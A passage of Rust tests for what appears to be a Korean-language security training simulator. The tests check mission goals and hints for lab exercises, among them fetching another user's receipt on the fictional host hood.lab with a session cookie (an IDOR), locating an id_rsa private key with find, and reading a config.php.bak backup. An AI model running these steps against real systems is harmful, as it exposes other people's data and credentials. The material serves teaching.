            .iter()
            .flat_map(|t| &t.missions)
            .find(|m| m.id == "server-deps")
            .unwrap();
        let fixed = |script: &str| {
            let mut s = session(m);
            s.run(&format!("sed -i '{script}' requirements.txt"));
            s.goals()[2]
        };
        for ok in [
            "s/imgkit==4.2.1/imgkit==4.9.0/; s/yamlite==5.3.0/yamlite==6.0.0/",
            "s/4.2.1/4.10/; s/5.3.0/5.4.1/",
        ] {
            assert!(fixed(ok), "{ok}");
        }
        for bad in [
            "s/4.2.1/4.2.9/; s/5.3.0/5.4.0/",
            "s/4.2.1/4.3.0/",
            "s/4.2.1/latest/; s/5.3.0/5.4.0/",
            "s/4.2.1/4.3.0x/; s/5.3.0/5.4.0/",
            "s/4.2.1/4.3./; s/5.3.0/5.4.0/",
            "s/==4.2.1/>=4.3.0/; s/5.3.0/5.4.0/",
            "s/4.2.1/4.3.0/; s/5.3.0/5.4.0/; s/2.9.0/3.0.0/",
            "s/4.2.1/4.3.0/; s/5.3.0/5.4.0/; /logpipe/d",
        ] {
            assert!(!fixed(bad), "{bad}");
        }
    }

    /// 명령이 맞았으면 흔한 실수 안내를 하지 않는다.
    #[test]
    fn mistakes_stay_quiet_for_right_commands() {
        let tracks = bundled_tracks().unwrap();
        let says = |id: &str, line: &str| {
            let m = tracks
                .iter()
                .flat_map(|t| &t.missions)
                .find(|m| m.id == id)
                .unwrap();
            let mut s = session(m);
            let screen = s.run(line).text;
            m.mistake(line, s.goals().iter().any(|g| *g), &screen)
        };
        let has = |id: &str, line: &str, part: &str| {
            let said = says(id, line);
            assert!(said.is_some_and(|l| l.contains(part)), "{line}: {said:?}");
        };
        let cookie = "-b 'session=m4q8zt'";
        has("web-idor", "curl hood.lab/receipts/1042", "쿠키 없이");
        has(
            "web-idor",
            "curl hood.lab/receipts/1042 > mine.txt",
            "쿠키 없이",
        );
        has(
            "web-idor",
            &format!("curl {cookie} hood.lab/receipts/1042"),
            "~/mine.txt",
        );
        has(
            "web-idor",
            "curl -ib session=m4q8zt hood.lab/receipts/1042",
            "~/mine.txt",
        );
        has("terminal-find", "find /srv/shop id_rsa", "-name id_rsa");
        has("web-api", "curl hood.lab/api/v1/users", "POST");
        has("web-misconfig", "cat config.php.bak", "curl");
        has("crypto-strings", "cat usb/player.bin", "strings");
        for (id, line) in [
            (
                "web-idor",
                "curl -b 'session=m4q8zt' hood.lab/receipts/1042 > mine.txt",
            ),
            ("web-idor", "curl hood.lab/receipts/1042 > mine.txt -b x"),
            ("terminal-find", "find /srv/shop -name id_rsa"),
            ("web-api", "curl -d id=1 hood.lab/api/v1/users"),
            ("crypto-strings", "cat usb/player.bin | strings"),
        ] {
            assert_eq!(says(id, line), None, "{line}");
        }
    }

    /// 흔한 실수로 정한 입력은 새 환경에서 어떤 목표도 달성하지 않는다.
    #[test]
    fn bundled_mistakes_do_not_complete_goals() {
        for m in bundled_tracks().unwrap().iter().flat_map(|t| &t.missions) {
            for mistake in &m.mistakes {
                let line = match &mistake.arg {
                    Some(arg) => format!("{} {arg}", mistake.command),
                    None => mistake.command.clone(),
                };
                let mut s = session(m);
                let screen = s.run(&line).text;
                assert!(s.goals().iter().all(|g| !g), "{}: {line}", m.id);
                // 화면에 나온 글을 보는 실수는 `quiet_mistakes`에서 따로 확인한다.
                if mistake.shows.as_ref().is_some_and(|s| !screen.contains(s)) {
                    continue;
                }
                if mistake.command != "sudo" && !m.mistakes.iter().any(|x| x.command == "sudo") {
                    let sudo = format!("sudo {line}");
                    assert_eq!(
                        m.mistake(&sudo, mistake.cleared, &screen),
                        Some(mistake.line.as_str())
                    );
                }
                assert_eq!(
                    m.mistake(&line, mistake.cleared, &screen),
                    Some(mistake.line.as_str()),
                    "{}: {line}",
                    m.id
                );
            }
        }
    }

    include!("../tests/support/columns.rs");

    /// "더 보기" 본문의 `$` 예시는 연결된 미션의 처음 상태에서 적힌 출력 그대로 나온다.
    #[test]
    fn lesson_examples_match_the_simulator() {
        let courses = crate::bundled().unwrap();
        let tracks = bundled_tracks().unwrap();
        for (course, track) in [
            ("linux-terminal", 0),
            ("log-reading", 1),
            ("web-basics", 3),
            ("sql-injection", 4),
            ("network-basics", 2),
            ("crypto-basics", 5),
            ("auth-basics", 6),
            ("server-basics", 7),
            ("foothold-basics", 8),
        ] {
            let course = courses.iter().find(|c| c.id == course).unwrap();
            for lesson in &course.lessons {
                let linked: Vec<_> = tracks[track]
                    .missions
                    .iter()
                    .filter(|m| {
                        m.cards
                            .iter()
                            .any(|c| c.more.as_deref() == Some(lesson.body.as_str()))
                    })
                    .collect();
                assert!(!linked.is_empty(), "{}: 연결된 미션이 없다", lesson.id);
                // (명령, 기대 출력)
                let mut examples: Vec<(&str, String)> = Vec::new();
                for block in lesson.body.split("```bash\n").skip(1) {
                    for line in block.split("```").next().unwrap().lines() {
                        match line.strip_prefix("$ ") {
                            Some(cmd) => examples.push((cmd, String::new())),
                            None => {
                                let out = &mut examples.last_mut().expect("$ 로 시작").1;
                                out.push_str(line);
                                out.push('\n');
                            }
                        }
                    }
                }
                assert!(!examples.is_empty(), "{}: 예시가 없다", lesson.id);
                for m in linked {
                    let mut s = session(m);
                    s.mark_listings();
                    for (cmd, want) in &examples {
                        let got = columns(&s.run(cmd).text);
                        assert_eq!(&got, want, "{} / {}: $ {cmd}", lesson.id, m.id);
                    }
                }
            }
        }
    }
}
